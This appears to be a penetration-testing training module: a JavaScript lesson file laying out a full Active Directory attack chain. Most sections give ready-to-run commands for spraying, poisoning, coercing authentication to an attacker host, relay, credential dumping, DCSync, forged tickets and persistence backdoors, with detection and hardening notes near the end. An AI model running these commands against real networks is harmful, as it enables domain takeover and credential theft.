// ============================================================
// NullPath Mastery — Active Directory Kill Chain (Full Path)
// ------------------------------------------------------------
// A deep, phase-by-phase domain-compromise methodology modelled
// on the Orange Cyberdefense AD mindmap. Commands use NullPath's
// canonical placeholders so the Target bar fills them live:
//   10.10.10.x  → DC / target (RHOST)
//   10.10.14.x  → attacker    (LHOST)
//   corp.local  → domain      (DOMAIN)
//   USERNAME / PASSWORD → creds
// Modern tooling: netexec (nxc), Impacket, BloodHound-CE,
// Certipy, Rubeus, Coercer, bloodyAD.
// ============================================================

export default {
  id: 'ad-kill-chain',
  name: 'AD Kill Chain — Full Path',
  icon: '🗺️',
  status: 'active',
  description: 'The complete domain-compromise mindmap: no-creds → recon → foothold → privesc → lateral → dominance → persistence → trusts.',
  sections: [

    // ────────────────────────────────────────────────────────
    {
      title: '🧭 The Map: How This Chain Fits Together',
      content: `Active Directory compromise is a **loop**, not a straight line. You gather a foothold, use it to enumerate, find a new privilege, and repeat until you own the domain. Anchor every action to one question: **"what does this credential/context let me reach next?"**

The phases below mirror the Orange Cyberdefense AD mindmap. You rarely walk them in order — you jump wherever BloodHound shows the shortest path.

| Phase | Goal | You need |
|---|---|---|
| 0 — No creds | Get *any* valid credential | Network access only |
| 1 — Recon | Map users, groups, ACLs, trusts | 1 domain account |
| 2 — Foothold creds | Turn recon into more accounts | Cracked/looted creds |
| 3 — PrivEsc | Escalate via ACLs, delegation, ADCS | A path in BloodHound |
| 4 — Lateral | Move host-to-host | A hash or ticket |
| 5 — Dominance | DCSync / dump NTDS | Replication rights |
| 6 — Persistence | Survive password resets | KRBTGT / DA |
| 7 — Trusts | Pivot across domains/forests | Trust relationship |

**Golden rule:** dump everything into **BloodHound** early. It converts hours of manual ACL analysis into a "shortest path to Domain Admins" click.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 0 — No Credentials: Getting Your First Account',
      content: `You have network access but no username or password. Your job is to manufacture **one** valid credential from thin air.

### Anonymous / null enumeration
\`\`\`bash
# Enumerate the DC over SMB with a null session
nxc smb 10.10.10.x -u '' -p ''
nxc smb 10.10.10.x -u guest -p '' --shares --users --rid-brute

# Anonymous LDAP — often leaks the naming context + some users
ldapsearch -x -H ldap://10.10.10.x -s base namingcontexts
ldapsearch -x -H ldap://10.10.10.x -b "DC=corp,DC=local" '(objectClass=user)' sAMAccountName
\`\`\`

### RID cycling → user list (no creds)
\`\`\`bash
# Brute the RID range to recover valid domain usernames
nxc smb 10.10.10.x -u guest -p '' --rid-brute 10000
impacket-lookupsid corp.local/guest@10.10.10.x -no-pass
\`\`\`

### Username-only attacks
\`\`\`bash
# kerbrute confirms which usernames are real (no lockout risk)
kerbrute userenum -d corp.local --dc 10.10.10.x users.txt

# AS-REP roast: some accounts have pre-auth disabled — no password needed
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip 10.10.10.x -no-pass -format hashcat
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
\`\`\`

### Low-and-slow password spray
\`\`\`bash
# ONE password across ALL users — stay under the lockout threshold
nxc smb 10.10.10.x -u users.txt -p 'Welcome2024!' --continue-on-success
kerbrute passwordspray -d corp.local --dc 10.10.10.x users.txt 'Spring2024!'
\`\`\`

💡 **Check the lockout policy first** (\`nxc smb 10.10.10.x -u '' -p '' --pass-pol\`). Spray 1 password, wait the observation window, spray the next. Seasonal + \`CompanyName123!\` patterns win constantly.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 0b — Network Poisoning & Coercion (Internal)',
      content: `On an internal engagement you can often **make** a credential come to you.

### LLMNR / NBT-NS / mDNS poisoning
\`\`\`bash
# Answer broadcast name-resolution and capture NetNTLMv2
sudo responder -I eth0 -dwv
# Crack the captured hash
hashcat -m 5600 responder.hash /usr/share/wordlists/rockyou.txt
\`\`\`

### IPv6 takeover (mitm6) → relay to LDAP
\`\`\`bash
# mitm6 becomes the primary DNS via rogue DHCPv6, then relay auth
sudo mitm6 -d corp.local
impacket-ntlmrelayx -6 -t ldaps://10.10.10.x -wh fakewpad.corp.local --delegate-access
\`\`\`

### Coercion — force a machine to authenticate to you
\`\`\`bash
# PetitPotam / PrinterBug / DFSCoerce all coerce SMB auth from a target
coercer coerce -u USERNAME -p PASSWORD -d corp.local -t 10.10.10.x -l 10.10.14.x
# Classic PrinterBug
impacket-printerbug corp.local/USERNAME:PASSWORD@10.10.10.x 10.10.14.x
\`\`\`

Coerced authentication becomes devastating when **relayed** (next: relay to ADCS or LDAP for instant escalation).

⚠️ **OpSec:** Responder and mitm6 are noisy and disrupt the network. Scope them carefully and prefer targeted coercion on real engagements.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 1 — Recon: Map the Domain with BloodHound',
      content: `The moment you have **one** credential, collect the whole graph. BloodHound turns "I have a low-priv user" into "here is the 3-hop path to Domain Admin."

### Collect
\`\`\`bash
# Remote collection with netexec's BloodHound module or the python collector
bloodhound-python -u USERNAME -p PASSWORD -d corp.local -dc dc01.corp.local -c All --zip
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD --bloodhound --collection-method All --dns-server 10.10.10.x
\`\`\`

### Enumerate everything else in parallel
\`\`\`bash
# Users, groups, computers, policies
nxc smb 10.10.10.x -u USERNAME -p PASSWORD --users --groups --computers
nxc smb 10.10.10.x -u USERNAME -p PASSWORD --pass-pol

# Full LDAP dump to HTML/JSON for offline grepping
ldapdomaindump -u 'corp.local\\USERNAME' -p PASSWORD 10.10.10.x -o ldapdump/

# Find "roastable" and delegation objects fast
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD --asreproast asrep.txt --kerberoasting kerb.txt
\`\`\`

### What to look for in BloodHound
- **Shortest Path to Domain Admins** (the money query)
- Accounts you own → **Outbound Control** edges (GenericAll, WriteDACL, AddMember…)
- **Kerberoastable** / **AS-REP roastable** users
- **Unconstrained** / **Constrained** / **RBCD** delegation
- Sessions of privileged users on machines you can reach
- **Owned** everything you compromise — it re-computes paths for you

💡 Mark nodes as *Owned* as you go. BloodHound's "Shortest paths from Owned principals" is the single best next-step generator in AD.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 2 — Kerberos Roasting (Foothold → Better Creds)',
      content: `Two offline-crackable attacks that any domain user can run. These convert a weak account into a stronger one.

### Kerberoasting (service accounts with SPNs)
\`\`\`bash
impacket-GetUserSPNs corp.local/USERNAME:PASSWORD -dc-ip 10.10.10.x -request -outputfile kerb.hash
# Rubeus from a Windows foothold
Rubeus.exe kerberoast /nowrap /outfile:kerb.hash
# Crack (TGS-REP = mode 13100)
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
\`\`\`

### AS-REP Roasting (pre-auth disabled)
\`\`\`bash
impacket-GetNPUsers corp.local/USERNAME:PASSWORD -dc-ip 10.10.10.x -request -format hashcat -outputfile asrep.hash
# Crack (AS-REP = mode 18200)
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
\`\`\`

### Targeted Kerberoast (if you can write an SPN)
\`\`\`bash
# Have GenericWrite on a user? Give it an SPN, roast it, remove the SPN
targetedKerberoast.py -v -d corp.local -u USERNAME -p PASSWORD
\`\`\`

| Attack | Hashcat mode | Needs |
|---|---|---|
| Kerberoast | 13100 | Any domain user + target has SPN |
| AS-REP Roast | 18200 | Account with pre-auth disabled |
| NetNTLMv2 | 5600 | Poisoning / coercion |

💡 Service accounts are frequently over-privileged (SQL admins, backup operators). A cracked SPN account is often a straight shot to a privileged group.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 2b — Loot Credentials from Shares & Objects',
      content: `Half of AD wins are **passwords lying around**, not exploits.

### Readable shares & SYSVOL
\`\`\`bash
# Spider every share you can read
nxc smb 10.10.10.x -u USERNAME -p PASSWORD --shares
manspider 10.10.10.x -u USERNAME -p PASSWORD -f 'passw' 'cred' '.kdbx' 'config'

# GPP cpassword in SYSVOL (AES key is public → instantly decryptable)
nxc smb 10.10.10.x -u USERNAME -p PASSWORD -M gpp_password
\`\`\`

### LDAP description fields & LAPS
\`\`\`bash
# Admins hide passwords in description/info attributes constantly
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD -M get-desc-users
# Read LAPS (local admin) passwords if your account is allowed
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD -M laps
# Read gMSA managed passwords
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD --gmsa
\`\`\`

### Password reuse sweep
\`\`\`bash
# Validate a found password across the whole subnet — reuse is everywhere
nxc smb 10.10.10.0/24 -u USERNAME -p PASSWORD --continue-on-success
\`\`\`

💡 A local admin password found via LAPS/GPP often unlocks a machine with a **Domain Admin session** in memory — pivot to Phase 4 credential theft immediately.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 3 — ACL & Object Abuse',
      content: `BloodHound shows an **outbound control edge** from an account you own. Each edge is a concrete escalation.

### Force-change a user's password (GenericAll / ForceChangePassword)
\`\`\`bash
bloodyAD --host 10.10.10.x -d corp.local -u USERNAME -p PASSWORD set password TARGETUSER 'NewP@ssw0rd!'
net rpc password TARGETUSER 'NewP@ssw0rd!' -U corp.local/USERNAME%PASSWORD -S 10.10.10.x
\`\`\`

### Add yourself to a privileged group (GenericWrite / AddMember)
\`\`\`bash
bloodyAD --host 10.10.10.x -d corp.local -u USERNAME -p PASSWORD add groupMember 'Domain Admins' USERNAME
\`\`\`

### Grant yourself DCSync (WriteDACL on the domain)
\`\`\`bash
impacket-dacledit -action write -rights DCSync -principal USERNAME \\
  -target-dn 'DC=corp,DC=local' 'corp.local/USERNAME:PASSWORD'
\`\`\`

### Shadow Credentials (GenericWrite → own the account via PKINIT)
\`\`\`bash
# Add a key credential, then authenticate as the target with a cert
certipy shadow auto -u USERNAME@corp.local -p PASSWORD -account TARGETUSER -dc-ip 10.10.10.x
pywhisker -d corp.local -u USERNAME -p PASSWORD --target TARGETUSER --action add
\`\`\`

| BloodHound edge | Abuse |
|---|---|
| GenericAll / GenericWrite | Shadow creds, targeted Kerberoast, reset pw |
| WriteDACL | Grant yourself DCSync |
| WriteOwner | Take ownership → grant GenericAll |
| ForceChangePassword | Reset the target's password |
| AddMember | Add to a privileged group |
| AddKeyCredentialLink | Shadow Credentials (PKINIT) |

💡 **Shadow Credentials** is the cleanest modern abuse: no password reset (less disruptive/detectable), and you get an NT hash + TGT for the target.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 3b — Kerberos Delegation Abuse',
      content: `Delegation lets a service act "on behalf of" a user. Misconfigured, it lets **you** act as a Domain Admin.

### Unconstrained delegation (TGTs cached on the host)
\`\`\`bash
# Own a host with unconstrained delegation, then coerce a DC to auth to it —
# its TGT lands in memory. Combine with PrinterBug/PetitPotam.
Rubeus.exe monitor /interval:5 /nowrap
impacket-printerbug corp.local/USERNAME:PASSWORD@DC_IP ATTACKER_HOST
\`\`\`

### Constrained delegation (S4U2Self + S4U2Proxy)
\`\`\`bash
impacket-findDelegation corp.local/USERNAME:PASSWORD -dc-ip 10.10.10.x
# Impersonate Administrator to the allowed SPN
impacket-getST -spn cifs/dc01.corp.local -impersonate Administrator \\
  corp.local/SVC_USER:PASSWORD -dc-ip 10.10.10.x
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local
\`\`\`

### Resource-Based Constrained Delegation (RBCD)
\`\`\`bash
# Have GenericWrite on a computer? Add a controlled machine acct as its delegate.
impacket-addcomputer corp.local/USERNAME:PASSWORD -computer-name 'EVIL$' -computer-pass 'Pass123!' -dc-ip 10.10.10.x
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write corp.local/USERNAME:PASSWORD
impacket-getST -spn cifs/target.corp.local -impersonate Administrator 'corp.local/EVIL$:Pass123!'
\`\`\`

⚠️ Requires the DC to allow machine-account creation (\`ms-DS-MachineAccountQuota > 0\`, default 10). Check with \`nxc ldap 10.10.10.x -u USERNAME -p PASSWORD -M maq\`.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 3c — ADCS Certificate Abuse (ESC1–ESC16)',
      content: `Active Directory Certificate Services is the most reliable modern escalation. A vulnerable template = Domain Admin.

### Find vulnerable templates
\`\`\`bash
certipy find -u USERNAME@corp.local -p PASSWORD -dc-ip 10.10.10.x -vulnerable -stdout
\`\`\`

### ESC1 — enrollee supplies subject (request a cert AS Administrator)
\`\`\`bash
certipy req -u USERNAME@corp.local -p PASSWORD -dc-ip 10.10.10.x \\
  -ca CORP-CA -template VulnTemplate -upn administrator@corp.local
# Authenticate with the cert → recover the NT hash + a TGT
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.x
\`\`\`

### ESC8 — relay NTLM to the CA web endpoint
\`\`\`bash
impacket-ntlmrelayx -t http://10.10.10.x/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# then coerce a DC to authenticate (PetitPotam) → you get a DC certificate
\`\`\`

| ESC | Misconfiguration |
|---|---|
| ESC1 | Template lets enrollee supply SAN (→ any UPN) |
| ESC2 | Any Purpose / no EKU restriction |
| ESC3 | Enrollment Agent template abuse |
| ESC4 | You have write access over a template |
| ESC6 | CA has EDITF_ATTRIBUTESUBJECTALTNAME2 |
| ESC8 | HTTP enrollment → NTLM relay |
| ESC9/10 | Weak cert mapping (no strong binding) |
| ESC11 | Relay to CA's ICertPassage RPC |

💡 Certificates survive password resets — an ESC1 cert for \`administrator\` is both instant escalation **and** long-term persistence.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 4 — Lateral Movement & Execution',
      content: `You have a hash, a password, or a ticket. Now move host-to-host and hunt for privileged sessions.

### Pass-the-Hash / Pass-the-Password
\`\`\`bash
# Validate access across the network first (look for Pwn3d!)
nxc smb 10.10.10.0/24 -u USERNAME -H <NT_HASH> --continue-on-success
# Execute
impacket-psexec  corp.local/USERNAME@10.10.10.x -hashes :<NT_HASH>   # SYSTEM, noisy
impacket-wmiexec corp.local/USERNAME@10.10.10.x -hashes :<NT_HASH>   # stealthier, no service
impacket-atexec  corp.local/USERNAME@10.10.10.x -hashes :<NT_HASH>   # scheduled task
evil-winrm -i 10.10.10.x -u USERNAME -H <NT_HASH>                    # interactive PS
\`\`\`

### Overpass-the-Hash & Pass-the-Ticket
\`\`\`bash
# NT hash → Kerberos TGT (moves you from NTLM to Kerberos)
impacket-getTGT corp.local/USERNAME -hashes :<NT_HASH>
export KRB5CCNAME=USERNAME.ccache
impacket-psexec -k -no-pass corp.local/USERNAME@dc01.corp.local
\`\`\`

### Steal credentials from a host you control
\`\`\`bash
# Local SAM + LSA secrets + cached creds
nxc smb 10.10.10.x -u Administrator -H <LOCAL_HASH> --sam --lsa
# LSASS memory (grab DA sessions) — remote, no Mimikatz on disk
nxc smb 10.10.10.x -u Administrator -H <LOCAL_HASH> -M lsassy
\`\`\`

| Exec method | Port | Noise | Artifact |
|---|---|---|---|
| psexec | 445 | High | Creates a service |
| smbexec | 445 | Med | Semi-interactive, no binary |
| wmiexec | 135/445 | Low | WMI process, no service |
| atexec | 445 | Low | Scheduled task |
| winrm | 5985 | Low | Native remote PS |

💡 \`nxc\`'s **Pwn3d!** flag on a host = local admin. That's your cue to dump LSASS and look for a Domain Admin token.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 5 — Domain Dominance: DCSync & NTDS',
      content: `You have replication rights (DA, or WriteDACL-granted DCSync). Extract **every** credential in the domain.

### DCSync a single account (fast, targeted)
\`\`\`bash
impacket-secretsdump corp.local/USERNAME:PASSWORD@10.10.10.x -just-dc-user Administrator
# The crown jewel — the KRBTGT hash (enables Golden Tickets)
impacket-secretsdump corp.local/USERNAME:PASSWORD@10.10.10.x -just-dc-user krbtgt
\`\`\`

### Dump the entire domain (NTDS.dit)
\`\`\`bash
impacket-secretsdump corp.local/USERNAME:PASSWORD@10.10.10.x -just-dc-ntlm
nxc smb 10.10.10.x -u USERNAME -p PASSWORD --ntds        # via netexec
\`\`\`

### Then crack or pass
\`\`\`bash
# Crack the whole dump at once
hashcat -m 1000 ntds.hashes /usr/share/wordlists/rockyou.txt
# Or just pass-the-hash as Administrator everywhere
nxc smb 10.10.10.0/24 -u Administrator -H <ADMIN_NT_HASH> --local-auth
\`\`\`

⚠️ DCSync is logged as **DS-Replication-Get-Changes** (Event 4662) from a non-DC principal — a top blue-team detection. On a real engagement, do it once, deliberately, from an expected admin context.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 6 — Persistence (Post-Dominance)',
      content: `You own the domain. These techniques survive password resets and remediation — use only within scope and clean up afterward.

### Golden Ticket (forge any TGT with the KRBTGT hash)
\`\`\`bash
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local
\`\`\`

### Silver Ticket (forge a service ticket — no DC contact)
\`\`\`bash
# Uses a service account/computer hash; stealthier, scoped to one service
impacket-ticketer -nthash <SERVICE_HASH> -domain-sid <DOMAIN_SID> -domain corp.local \\
  -spn cifs/target.corp.local Administrator
\`\`\`

### Diamond / Sapphire Ticket (modify a real TGT — harder to detect)
\`\`\`bash
Rubeus.exe diamond /krbkey:<KRBTGT_AES> /user:USERNAME /password:PASSWORD /ticketuser:Administrator
\`\`\`

### Durable backdoors
- **DSRM** — enable the DC's local admin for network logon
- **AdminSDHolder** — write an ACE so a controlled user is auto-restored to DA rights every hour
- **SID History** — inject Enterprise Admin SID into a low-priv account
- **Certificate persistence** — an ESC1 cert for \`administrator\` is valid for years

⚠️ Rotating **KRBTGT twice** kills Golden Tickets. Real remediation of a fully-compromised domain often means a rebuild — document everything you touch.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: 'Phase 7 — Trusts: Crossing Domains & Forests',
      content: `Enterprises are rarely one domain. Trusts let you pivot — and are frequently the actual objective.

### Enumerate trusts
\`\`\`bash
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD -M enum_trusts
impacket-findDelegation corp.local/USERNAME:PASSWORD -dc-ip 10.10.10.x
bloodyAD --host 10.10.10.x -d corp.local -u USERNAME -p PASSWORD get trusts
\`\`\`

### Child → Parent (intra-forest): SID History injection
\`\`\`bash
# With child-domain DA + the child KRBTGT, forge a golden ticket carrying the
# Enterprise Admins SID of the parent (SID 519) — instant forest root.
impacket-ticketer -nthash <CHILD_KRBTGT> -domain-sid <CHILD_SID> -domain child.corp.local \\
  -extra-sid <PARENT_SID>-519 Administrator
\`\`\`

### Inter-forest: foreign group membership & trust keys
\`\`\`bash
# Find principals from your domain with rights in the trusting forest
nxc ldap 10.10.10.x -u USERNAME -p PASSWORD -M group-mem -o GROUP='Domain Admins'
# Dump the inter-realm trust key for cross-forest silver/golden tickets
impacket-secretsdump corp.local/USERNAME:PASSWORD@10.10.10.x -just-dc-user 'child.corp.local\\corp$'
\`\`\`

💡 **SID filtering** blocks SID-history injection across most *inter-forest* trusts but usually **not** *intra-forest* (parent/child). Child-domain compromise → forest root is a classic and reliable escalation.`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: '🛡️ Detection, OpSec & Defender Notes',
      content: `Knowing what the blue team sees makes you a better operator — and lets you write findings that actually help.

| Attack | Primary detection |
|---|---|
| Kerberoast | 4769 with RC4 (0x17) for many SPNs |
| AS-REP roast | 4768 with pre-auth not required |
| Password spray | Many 4771/4625 across accounts, one source |
| DCSync | 4662 (DS-Replication) from a non-DC |
| Golden Ticket | TGT with anomalous lifetime / missing 4768 |
| Coercion/Relay | 5145 + auth from unexpected host |
| ADCS abuse | 4886/4887 cert issuance for high-priv UPNs |

### Operator hygiene
- **Enumerate before you exploit** — noisy scans burn the engagement.
- Prefer **wmiexec/atexec** over psexec; prefer **Kerberos** over NTLM.
- **Shadow Credentials** and **certificates** are quieter than password resets.
- Log every credential and every change you make; **restore** what you altered.
- Time-box coercion/poisoning; they disrupt production networks.

### Defensive wins to recommend in the report
- Enforce SMB signing + LDAP channel binding (kills relay)
- Disable NTLM where possible; monitor 4662/4769
- Tier-0 isolation; LAPS; gMSA for service accounts
- Remove pre-auth-disabled and stale SPN accounts
- Harden/audit ADCS templates (Certipy has a defensive mode)
- Rotate KRBTGT on a schedule`,
    },

    // ────────────────────────────────────────────────────────
    {
      title: '📚 Deep-Dive Resources',
      content: `The references every AD operator keeps open in a browser tab.

### Methodology & mindmaps
- **Orange Cyberdefense — AD mindmap** · the master map this module follows → orange-cyberdefense.github.io/ocd-mindmaps
- **The Hacker Recipes (AD)** · the best per-technique reference → thehacker.recipes/ad
- **HackTricks — AD Methodology** · book.hacktricks.xyz
- **ired.team** · Kerberos & AD abuse experiments

### Tooling docs
- **BloodHound Community Edition** · bloodhound.specterops.io
- **NetExec (nxc)** · netexec.wiki — the crackmapexec successor
- **Impacket** · the example scripts you'll use daily
- **Certipy** · ADCS attack + defense
- **Rubeus** · Windows-side Kerberos abuse
- **bloodyAD / Coercer / pywhisker** · ACL, coercion, shadow creds

### Study labs
- **HackTheBox** Dante / Cybernetics / RastaLabs (AD pro labs)
- **TryHackMe** Zero-to-Hero AD path, "Attacktive Directory"
- **GOAD** (Game of Active Directory) — the best free self-hosted AD lab
- **Certifications** · OSCP (AD in exam), CRTP / CRTE (Altered Security), OSEP

💡 Build a home lab with **GOAD** and walk every phase in this module against it. Reading AD is nothing like *doing* AD — the muscle memory is the point.`,
    },
  ],

  keyTakeaways: [
    'AD compromise is a loop: credential → enumerate → new privilege → repeat. BloodHound picks the path.',
    'You can get a first credential with zero passwords: null sessions, RID cycling, AS-REP roast, spraying, LLMNR poisoning.',
    'Shadow Credentials and ADCS (ESC1) are the cleanest modern escalations — and they survive password resets.',
    'DCSync → KRBTGT → Golden Ticket is the classic endgame; child-domain → forest root via SID history is the classic trust escalation.',
    'Prefer Kerberos over NTLM and wmiexec over psexec; the quieter path finishes the engagement.',
    'Every offensive step has a detection — know it, and turn it into a defensive recommendation.',
  ],
};
